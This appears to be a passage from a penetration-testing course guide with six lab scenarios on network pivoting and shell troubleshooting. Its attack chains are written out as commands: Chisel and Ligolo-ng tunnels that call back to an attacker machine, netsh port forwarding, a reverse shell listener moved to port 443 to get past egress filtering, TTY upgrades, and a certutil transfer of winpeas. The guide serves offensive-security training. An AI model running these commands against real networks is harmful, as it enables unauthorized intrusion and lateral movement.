# Pivoting & Troubleshooting Scenarios (Scenarios 25–30)

**Difficulty**: Advanced  
**Prerequisites**: [Pivoting Fundamentals](../10-pivoting/01-pivoting-fundamentals.md), [Exploitation Troubleshooting](../06-exploitation/05-exploitation-troubleshooting.md)  
**Estimated Study Time**: 3.5 hours  

---

## Scenario 25: Dual-Homed Linux Host Pivot with Chisel Reverse SOCKS
* **Scenario Context**: Compromised web server has interfaces `192.168.50.100` (WAN) and `10.10.10.5` (LAN). Target DC is at `10.10.10.200`.
* **Attack Chain**:
  1. On Kali: Start Chisel server: `./chisel server --reverse --port 8000`.
  2. On Pivot: `./chisel client 192.168.50.20:8000 R:1080:socks`.
  3. On Kali: `proxychains nxc smb 10.10.10.200 -u 'admin' -p 'pass'`.

---

## Scenario 26: Full Subnet Layer-3 Routing with Ligolo-ng
* **Scenario Context**: Routing entire internal subnet `10.10.10.0/24` to run native Nmap and Metasploit.
* **Attack Chain**:
  1. Kali: Set up `tun` adapter: `sudo ip tuntap add user kali mode tun ligolo && sudo ip link set ligolo up`.
  2. Kali: `./proxy -selfcert -laddr 0.0.0.0:11601`.
  3. Target: `./agent -connect 192.168.50.20:11601 -ignore-cert`.
  4. Kali proxy prompt: `session` -> `start`.
  5. Kali terminal: `sudo ip route add 10.10.10.0/24 dev ligolo`.
  6. Execute native scans: `nmap -sV -p 80,445 10.10.10.200`.

---

## Scenario 27: Port Forwarding Hidden Loopback Web Service on Windows
* **Scenario Context**: Compromised Windows machine hosts internal API on `127.0.0.1:8080`.
* **Attack Chain**:
  1. Forward loopback port using Netsh:
     ```cmd
     netsh interface portproxy add v4tov4 listenport=9090 listenaddress=0.0.0.0 connectport=8080 connectaddress=127.0.0.1
     ```
  2. Access API directly from Kali: `curl http://192.168.50.100:9090`.

---

## Scenario 28: Stuck Reverse Shell Blocked by Outbound Egress Firewall
* **Scenario Context**: Exploit triggers, but reverse shell never connects back to Kali on port 4444.
* **Attack Chain**:
  1. Diagnosis: Outbound firewall blocks non-standard ports.
  2. Switch listener to standard allowed egress ports (Port 80, 443, or 53):
     ```bash
     nc -lvnp 443
     ```
  3. Update payload to target Port 443. Shell connects immediately!

---

## Scenario 29: Stabilizing Unstable Dumb Shell to Full TTY
* **Scenario Context**: Landed netcat shell; pressing `Ctrl+C` kills session, and `nano` fails with "no tty".
* **Attack Chain**:
  1. In netcat shell: `python3 -c 'import pty; pty.spawn("/bin/bash")'`.
  2. Press `Ctrl+Z` to background shell.
  3. On Kali: `stty raw -echo; fg`.
  4. Press `Enter` twice.
  5. In stabilized shell: `export TERM=xterm-256color && stty rows 38 cols 160`.

---

## Scenario 30: Fixing Corrupted Binary File Transfers
* **Scenario Context**: Executable transferred to Windows target fails with "The system cannot execute the specified program."
* **Attack Chain**:
  1. Diagnosis: HTTP file download truncated or corrupted by antivirus/encoding.
  2. Solution: Encode binary to Base64 on Kali:
     ```bash
     base64 -w 0 winpeas.exe > winpeas.b64
     ```
  3. Transfer text file or paste into terminal, decode on Windows with Certutil:
     ```cmd
     certutil -decode winpeas.b64 winpeas.exe
     ```
  4. Verify MD5 hash matches Kali source (`certutil -hashfile winpeas.exe MD5`).
